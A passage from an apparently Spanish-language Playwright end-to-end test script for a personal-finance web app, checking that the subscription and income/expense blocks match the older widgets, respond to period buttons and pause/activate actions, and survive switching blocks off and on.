  const opciones = async () => (await gal.getByRole("menuitem").allInnerTexts()).join(",");
  await (await enBloque(paus)).locator("li b").first().click({ button: "right" });
  await espera(async () => (await opciones()).includes("Cambiar el nombre"), "clic derecho en una pausada abre su menú");
  await gal.keyboard.press("Escape");
  await (await enBloque(paus)).getByRole("button", { name: "Activar" }).click();
  await espera(async () => (await rest(ANA, "nodos?select=props&titulo=eq.Pausada"))[0].props.activa === true, "«Activar» la activa");
  await espera(async () => (await (await enBloque(paus)).innerText()).includes("Ninguna pausada"), "Pausadas queda vacía");
  await anual.scrollIntoViewIfNeeded();
  await espera(async () => (await (await enBloque(anual)).innerText()).includes("Pausada"), "y «En un año» la suma");
  // «Activas»: dice lo mismo que la de antes, abre el formulario de la web y pausa.
  const activas = ventana(gal, "suscripciones"); await activas.scrollIntoViewIfNeeded();
  await espera(async () => (await (await cuerpo(activas))?.innerText())?.includes("Gimnasio"), "«Activas» se dibuja");
  const fijaActivas = await gal.evaluate(`(async () => { const f = await import("/js/finanzas.js"); const x = document.querySelector("#finanzas .w-suscripciones"), v = x.cloneNode(false); v.id = "fija-a"; const h = x.querySelector("h3").cloneNode(true); v.append(h); v.sub = h.querySelector("small"); x.after(v); f.suscripciones(v)(); const t = [...v.querySelectorAll("li")].map((li) => li.textContent.replace(/\\s+/g, "")); v.remove(); return t; })()`);
  const bloqueActivas = await (await cuerpo(activas)).evaluate((x) => [...x.querySelectorAll("li")].map((li) => li.textContent.replace(/\s+/g, "")));
  vale(JSON.stringify(bloqueActivas) === JSON.stringify(fijaActivas), "«Activas» dice lo mismo que la de antes: " + JSON.stringify([fijaActivas[0], bloqueActivas[0]]));
  await activas.screenshot({ path: "/fotos/bloque-activas-PC.png" });
  const panel = gal.locator("#panel:not(.oculto)"), gimnasio = (await enBloque(activas)).locator("li", { hasText: "Gimnasio" });
  const enPanel = async (v) => (await panel.count()) === 1 && (await panel.locator("input,select").evaluateAll((xs) => xs.map((i) => i.value))).includes(v);
  const cerrarPanel = () => gal.evaluate(() => import("/js/panel.js").then((m) => m.cerrarPanel()));
  await gimnasio.getByRole("button", { name: "Editar" }).click();
  await espera(() => enPanel("Gimnasio"), "«Editar» abre el formulario de esa suscripción");
  await cerrarPanel();
  await (await enBloque(activas)).getByRole("button", { name: "+ Suscripción" }).click();
  await espera(() => enPanel("Mensual"), "«+ Suscripción» abre el formulario de una nueva, ya mensual");
  await gal.screenshot({ path: "/fotos/formulario-nueva.png" });
  await cerrarPanel();
  await gimnasio.getByRole("button", { name: "Pausar" }).click(); 
  await espera(async () => (await rest(ANA, "nodos?select=props&titulo=eq.Gimnasio&props->>periodo=eq.Semanal"))[0].props.activa === false, "«Pausar» la pausa");
  await espera(async () => (await (await enBloque(paus)).innerText()).includes("Gimnasio"), "y aparece en «Pausadas»");
  { // «Lo que entró y salió»: sigue el período elegido arriba y dice lo mismo que la de antes
    const hoy = new Date().toLocaleDateString("sv-SE"), antes = new Date(Date.now() - 40 * 864e5).toLocaleDateString("sv-SE");
    await rest(ANA, "registros", { method: "POST", body: JSON.stringify([{ clase: "ingreso", titulo: "Sueldo", valor: 500000, unidad: "CLP", fecha: hoy + "T12:00:00-03:00" },
      { clase: "gasto", titulo: "Feria", valor: 12000, unidad: "CLP", fecha: hoy + "T12:00:00-03:00" }, { clase: "gasto", titulo: "Viejo", valor: 7000, unidad: "CLP", fecha: antes + "T12:00:00-03:00" }]) });
    await abrir(gal); const v = ventana(gal, "entra-sale"); await gal.locator("#finanzas .tarjeta-bloque", { hasText: "Gasto" }).first().click(); await v.scrollIntoViewIfNeeded();
    const norm = (t) => t.replace(/\s+/g, "");
    const fija = () => gal.evaluate(async () => { const f = await import("/js/finanzas.js"); const x = document.querySelector("#finanzas .w-entra-sale"), c = x.cloneNode(false), h = x.querySelector("h3").cloneNode(true); c.append(h); c.sub = h.querySelector("small"); x.after(c); const tipo = document.querySelector("#finanzas .periodo-finanzas [aria-pressed=true]")?.textContent; f.entraSale(c, {})(); const t = c.sub.textContent + [...c.querySelectorAll(".entra-sale, .frase-finanzas")].map((e) => e.textContent).join(""); c.remove(); return t.replace(/\s+/g, ""); });
    const delBloque = async () => norm(await (await enBloque(v)).locator(".todo").innerText());
    await espera(async () => (await delBloque()) === await fija(), "«Lo que entró y salió» dice lo mismo que la de antes: " + await delBloque().catch(() => "-"));
    await v.screenshot({ path: "/fotos/bloque-entra-PC.png" });
    await gal.evaluate(async () => { const f = await import("/js/finanzas.js"); const x = document.querySelector("#finanzas .w-entra-sale"), c = x.cloneNode(false), h = x.querySelector("h3").cloneNode(true); c.id = "fija-e"; c.append(h); c.sub = h.querySelector("small"); x.after(c); f.entraSale(c, {})(); });
    await gal.locator("#fija-e").screenshot({ path: "/fotos/fija-entra-PC.png" }); await gal.evaluate(() => document.getElementById("fija-e").remove());
    await gal.locator("#finanzas .periodo-finanzas").getByRole("button", { name: "Año" }).click();
    await espera(async () => (await delBloque()).startsWith("Esteaño"), "al elegir «Año», el bloque lo sigue");
    await gal.locator("#finanzas .periodo-finanzas").getByRole("button", { name: "Semana" }).click();
    await espera(async () => (await delBloque()).startsWith("Estasemana"), "y al volver a «Semana»");
    await abrir(gal); await anual.scrollIntoViewIfNeeded();
  }
  const apagar = async (p_apagado) => { await rest(ANA, "rpc/apagar_bloques", { method: "POST", body: JSON.stringify({ p_cual: "todos", p_apagado }) }); await releer(gal); };
  await apagar(true);
  await espera(async () => (await anual.locator("iframe").count()) === 0 && (await anual.locator(".leyenda-partes").count()) === 1 && (await paus.locator("h3").count()) === 1 && !(await paus.innerText()).includes("null"), "apagados: vuelven las de antes, con su título");
  await apagar(false);
  await espera(async () => (await anual.locator("iframe").count()) === 1 && (await paus.locator("iframe").count()) === 1 && (await paus.locator("h3").innerText()).trim() === "Pausadas", "y vuelven los bloques, sin restos junto al título");
}
for (const [n, p] of Object.entries({ gal, galCel })) vale(!p.errores.length, `sin errores en ${n} ${p.errores.join(" / ").slice(0, 300)}`);
const [bien, mal] = resultado(); console.log(`\n${bien} bien, ${mal} mal`); await nav.close(); await iphone.close(); process.exit(mal ? 1 : 0);
